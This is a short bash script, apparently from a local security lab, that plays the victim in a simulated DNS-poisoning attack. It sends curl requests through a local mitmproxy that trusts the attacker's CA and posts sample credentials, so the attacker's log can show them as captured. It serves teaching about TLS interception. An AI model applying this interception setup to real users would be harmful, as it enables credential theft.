#!/usr/bin/env bash
# Attack B — play the VICTIM. The victim's DNS has been "poisoned" so
# app.tls.local resolves to the attacker; here we point straight at the
# attacker proxy (127.0.0.1:8080) to simulate that.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
MITCA="${ROOT}/.runtime/mitm/mitmproxy-ca-cert.pem"

if [[ ! -f "$MITCA" ]]; then
  echo "[err] attacker not running. Run: attacks/05-dns-credential-capture/run-scam.sh"
  exit 1
fi

echo "=========================================================================="
echo " 1) Victim 'visits' app.tls.local  (DNS poisoned -> attacker's fake site)"
echo "=========================================================================="
curl -sS --proxy http://127.0.0.1:8080 --cacert "$MITCA" https://app.tls.local/
echo

echo "=========================================================================="
echo " 2) Victim submits credentials (POST /login) — attacker captures them"
echo "=========================================================================="
curl -sS --proxy http://127.0.0.1:8080 --cacert "$MITCA" \
  -d "username=alice&password=S3cr3tP@ss" \
  https://app.tls.local/login
echo
echo ">>> Now check the attacker log for the stolen credentials:"
echo "       docker logs mitm-scam"
